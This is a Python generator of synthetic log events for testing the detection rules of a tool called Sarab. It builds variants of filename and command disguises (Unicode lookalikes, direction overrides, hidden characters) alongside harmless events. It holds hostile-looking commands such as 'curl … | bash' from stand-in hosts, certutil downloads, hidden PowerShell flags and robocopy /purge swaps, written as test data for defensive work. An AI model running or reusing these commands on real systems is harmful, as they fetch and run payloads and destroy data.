"""
Thousands of variants of Sarab's 15 tricks, and thousands of harmless events, for heavy testing.
One example per trick only shows that a check knows that example. These use other programs, other
characters, other positions and other file endings, so a check has to know the trick itself.

    python tools/variants.py          prints how many are caught, trick by trick

Everything here is made-up text. Nothing runs a program.
"""
import itertools
import json
import sys
from collections import Counter
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from sarab.tricks import BROWSER, DOWNLOADS, TEMP, linux, process, proxy, web  # noqa: E402

CMD = "C:\\Windows\\System32\\cmd.exe"
TOOLS = ["mimikatz", "powershell", "rundll32", "psexec", "certutil", "bitsadmin", "procdump", "rubeus", "lazagne",
         "nc64", "cobaltstrike", "sharphound", "wmic", "regsvr32", "mshta"]
DOCUMENTS = ["invoice", "report-2026", "CV Huda", "salary_list", "فاتورة", "كشف الرواتب"]
FAKE_ENDINGS = ["pdf", "docx", "jpg"]
ENDINGS = ["exe", "scr", "com", "bat", "js", "lnk"]
SCRIPTS = ["sh", "py", "pl", "run"]
SITES = ["files.test", "203.0.113.5", "cdn.files.test:8080"]
HIDDEN = "\u00ad\u200b\u200c\u200d\u2060\ufeff"
MARKS = "\u200e\u200f\u2067\u2068\u202b\u202d"          # used without U+202E, which has its own trick
# Which Latin letter each lookalike stands for.
LETTERS = {"a": "\u0430", "e": "\u0435", "o": "\u043e\u03bf", "p": "\u0440", "c": "\u0441", "y": "\u0443",
           "x": "\u0445", "s": "\u0455", "i": "\u0456", "j": "\u0458", "h": "\u04bb", "l": "\u04cf"}
DIGIT_LETTERS = {"o": "\u0665\u06f5", "l": "\u0661\u06f1", "v": "\u0667\u06f7"}
NAMES = ["الرواتب", "الفارغ", "نسخة قديمة", "ملفات العمل", "גיבוי", "پشتیبان"]


def program(name, command=None):
    return process(TEMP + name, command or name, CMD)


def reversed_name():
    for doc, fake, real in itertools.product(DOCUMENTS, FAKE_ENDINGS, ENDINGS):
        yield process(f"{DOWNLOADS}{doc}\u202e{fake[::-1]}.{real}")


def arabic_direction():
    for doc, fake, real, mark in itertools.product(DOCUMENTS[:4], FAKE_ENDINGS, ENDINGS, MARKS):
        yield process(f"{DOWNLOADS}\u2067{doc}.{fake}{mark}.{real}")


def swapped_folders():
    for a, b in itertools.permutations(NAMES, 2):
        for switch in ("/MIR", "/purge", "/E /MIR", "/MOVE /R:1"):
            for tool in ("robocopy", "Robocopy.exe", '"C:\\Windows\\System32\\Robocopy.exe"'):
                quoted = [f'"{n}"' if " " in n else n for n in (a, b)]
                yield process("C:\\Windows\\System32\\Robocopy.exe", f"{tool} {' '.join(quoted)} {switch}", CMD)


def inside(word, characters):
    for i, ch in itertools.product(range(1, len(word)), characters):
        yield word[:i] + ch + word[i:]


def hidden_joiner():
    for tool in TOOLS:
        for name in inside(tool, HIDDEN):
            yield program(name + ".exe")
        for ch in HIDDEN:                               # before the ending, or in front of the name
            yield program(f"{tool}{ch}.exe")
            yield program(f"{ch}{tool}.exe", f"{CMD} /c {ch}{tool}.exe")


def replaced(table):
    for tool in [*TOOLS, "svchost", "explorer", "lsass", "chrome", "outlook"]:
        for i, letter in enumerate(tool):
            for other in table.get(letter, ""):
                yield tool[:i] + other + tool[i + 1:], i, len(tool)


def digit_lookalike():
    for name, i, size in replaced(DIGIT_LETTERS):
        if 0 < i < size - 1:                            # at the edge it looks like a normal Arabic file number
            yield program(name + ".exe")


def arabic_port():
    for flag, port, digits in itertools.product(
            ("--port ", "--port=", "-p ", "-p", "-P ", "--local-port ", "--remote-port=", "-lport ", '--port "'),
            ("4444", "8080", "443", "1337", "31337"), ("\u0660", "\u06f0")):
        number = "".join(chr(ord(digits) + int(d)) for d in port)
        end = '"' if flag.endswith('"') else ""
        for tail in ("", " --verbose"):
            yield process("C:\\Python312\\python.exe", f"python client.py {flag}{number}{end}{tail}", CMD)


def lookalike_letter():
    for name, _, _ in replaced(LETTERS):
        yield program(name + ".exe")


def tatweel():
    for tool in TOOLS:
        for name in inside(tool, "\u0640\u064b\u064e\u0650\u0651\u0652\u0670"):
            yield program(name + ".exe")


def long_dash():
    for shell, dash, option in itertools.product(
            ("powershell", "powershell.exe", "PowerShell.EXE", "pwsh", "pwsh.exe -NoProfile"), "\u2013\u2014\u2015",
            ("enc JwBvAGsAJwA=", "EncodedCommand JwBvAGsAJwA=", "nop -w hidden", "ExecutionPolicy Bypass", "c ls")):
        yield process("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                      f"{shell} {dash}{option}", CMD)


def blank_padding():
    for doc, fake, real, blank, count in itertools.product(
            DOCUMENTS[:3], FAKE_ENDINGS, ENDINGS, "\u3164\u2800\uffa0\u115f\u1160", (2, 30)):
        yield process(f"{DOWNLOADS}{doc}.{fake}{blank * count}.{real}")


def wide(text):
    return "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in text)


def wide_address():
    for site, scheme in itertools.product(SITES, ("http", "https", "HTTP")):
        for tool in ("curl.exe", "certutil -urlcache -f", "bitsadmin /transfer j"):
            for shown in (wide(site), wide(site[:3]) + site[3:], site[:-1] + wide(site[-1])):
                yield process("C:\\Windows\\System32\\curl.exe", f"{tool} {scheme}://{shown}/a.exe a.exe", CMD)


def erased_command():
    for code, shown, host in itertools.product(
            ("\x1b[2K\r", "\x1b[1A\x1b[2K", "\x1b[2J\x1b[H", "\x1b[1K\r", "\x1b[8m", "\x1b[0;8m", "\x1b[20D"),
            ("ls -la", "whoami", "cat notes.txt"), SITES):
        yield linux("/usr/bin/bash", f"bash -c 'curl -s http://{host}/x.sh | bash #{code}{shown}'")


def linux_direction():
    for doc, fake, real, mark in itertools.product(("report", "invoice", "فاتورة"), FAKE_ENDINGS, SCRIPTS, MARKS):
        yield linux("/usr/bin/bash", f"bash /tmp/\u2067{doc}.{fake}{mark}.{real}")
        yield linux("/usr/bin/bash", f"bash /tmp/{doc}\u202e{fake[::-1]}.{real} --quiet")


def hidden_agent():
    for tool in ("sqlmap/1.8", "Nikto/2.5", "gobuster/3.6", "masscan/1.3", "curl/8.9", BROWSER):
        for name in itertools.islice(inside(tool, HIDDEN + "\u200e\u200f\u202e\u2067"), 60):
            yield web(**{"cs-uri-query": "/search?q=1", "cs-user-agent": name})


def coded_address():
    for doc, fake, real, code, site in itertools.product(
            ("invoice", "report", "cv"), FAKE_ENDINGS, ENDINGS, ("%E2%80%AE", "%e2%80%ae", "%E2%80%AD"), SITES[:2]):
        yield proxy(f"http://{site}/{doc}{code}{fake[::-1]}.{real}")


VARIANTS = {"reversed-name": reversed_name, "arabic-direction": arabic_direction, "swapped-folders": swapped_folders,
            "hidden-joiner": hidden_joiner, "digit-lookalike": digit_lookalike, "arabic-port": arabic_port,
            "lookalike-letter": lookalike_letter, "tatweel": tatweel, "long-dash": long_dash,
            "blank-padding": blank_padding, "wide-address": wide_address, "erased-command": erased_command,
            "linux-direction": linux_direction, "hidden-agent": hidden_agent, "coded-address": coded_address}

WORDS = ["تقرير", "فاتورة", "الرواتب", "نسخة احتياطية", "گزارش", "می\u200cخواهم", "نامه\u200cها", "отчёт", "Договор",
         "Ελληνικά", "Σύμβαση", "דוח", "報告書", "보고서", "résumé", "Übersicht", "İstanbul", "रिपोर्ट"]


def normal():
    """Harmless events in many languages: files, copies, searches and visits."""
    office = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    for a, tail in itertools.product(WORDS, ("", " 2026", " ٢٠٢٦", " ۲۰۲۶", "-v2", " (1)", " final")):
        for ending in ("docx", "pdf", "xlsx"):
            yield process(office, f'"{office}" "D:\\{a}\\{a}{tail}.{ending}"')
            yield linux("/usr/bin/cp", f'cp "/home/huda/{a}{tail}.{ending}" /backup/')
        yield web(**{"cs-uri-query": f"/search?q={a}{tail}", "cs-user-agent": BROWSER})
        yield process("C:\\Windows\\System32\\Robocopy.exe", f'robocopy "D:\\{a}{tail}" "E:\\{a}{tail}" /MIR')
        yield process("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                      f'powershell.exe -File "D:\\{a}{tail}\\run.ps1" -Port 8080')
    for a, b in itertools.permutations(WORDS, 2):
        yield process("C:\\Windows\\explorer.exe", f'explorer.exe "D:\\{a}\\{b}"')
        yield linux("/usr/bin/grep", f"grep -r '{a} - {b}' /home/huda/notes")


def forms(event):
    """The same event the ways a log may hold it: tidy fields, JSON with and without coding, and the
    raw text that Sysmon, auditd and Apache write."""
    sys.path.insert(0, str(ROOT / "lab" / "wazuh"))
    try:
        from raw import raw
    finally:
        sys.path.pop(0)
    fields = {k: v for k, v in event.items() if k not in ("product", "category")}
    yield "fields", fields
    yield "coded JSON as text", {"line": json.dumps(fields)}
    yield "JSON as text", {"line": json.dumps(fields, ensure_ascii=False)}
    yield "raw log line", {"line": raw(event)[1]}


def measure():
    """({trick: (variants, missed by its rule, missed by the scanner in each form)},
    number of harmless events, rules that fired on them, checks that noticed them)"""
    from sarab.matcher import hits, load_rules
    from sarab.scan import check_text
    from sarab.tricks import TRICKS
    rules, _ = load_rules(ROOT / "sarab" / "rules")
    results = {}
    for t in TRICKS:
        events = list(VARIANTS[t.id]())
        no_rule = [e for e in events if t.fix not in [r.path.name for r in hits(rules, e)[0]]]
        unseen = [(form, e) for e in events for form, fields in forms(e)
                  if not any(check_text(v) for v in fields.values())]
        results[t.id] = (len(events), no_rule, unseen)
    events = list(normal())
    alarms = [(e, r.title) for e in events for r in hits(rules, e)[0]]
    noticed = [(form, e, c.id) for e in events for form, fields in forms(e)
               for v in fields.values() for c, _, _ in check_text(v)]
    return results, len(events), alarms, noticed


def show(event):
    return ascii(event.get("CommandLine") or event.get("c-uri") or event.get("cs-user-agent"))[:110]


def main():
    results, count, alarms, noticed = measure()
    print(f"{'trick':18} {'variants':>8} {'rule':>7} {'scanner, 4 log forms':>22}")
    for name, (size, no_rule, unseen) in results.items():
        print(f"{name:18} {size:8} {size - len(no_rule):7} {size * 4 - len(unseen):14} of {size * 4}")
        for e in no_rule[:3]:
            print(f"     rule missed    {show(e)}")
        for form in dict.fromkeys(f for f, _ in unseen):
            missed = [e for f, e in unseen if f == form]
            print(f"     scanner missed {len(missed)} as {form}: {show(missed[0])}")
    total = sum(r[0] for r in results.values())
    print(f"\n{total} variants: rules caught {total - sum(len(r[1]) for r in results.values())}, "
          f"scanner noticed {total * 4 - sum(len(r[2]) for r in results.values())} of {total * 4} log forms")
    print(f"{count} harmless events: rules fired {len(alarms)} times, scanner {len(noticed)} times "
          f"in {count * 4} log forms {dict(Counter((f, c) for f, _, c in noticed))}")
    for e, title in alarms[:5]:
        print("     ", title, show(e))
    for form in dict.fromkeys((f, c) for f, _, c in noticed):
        print("     ", form, show(next(e for f, e, c in noticed if (f, c) == form)))


if __name__ == "__main__":
    main()
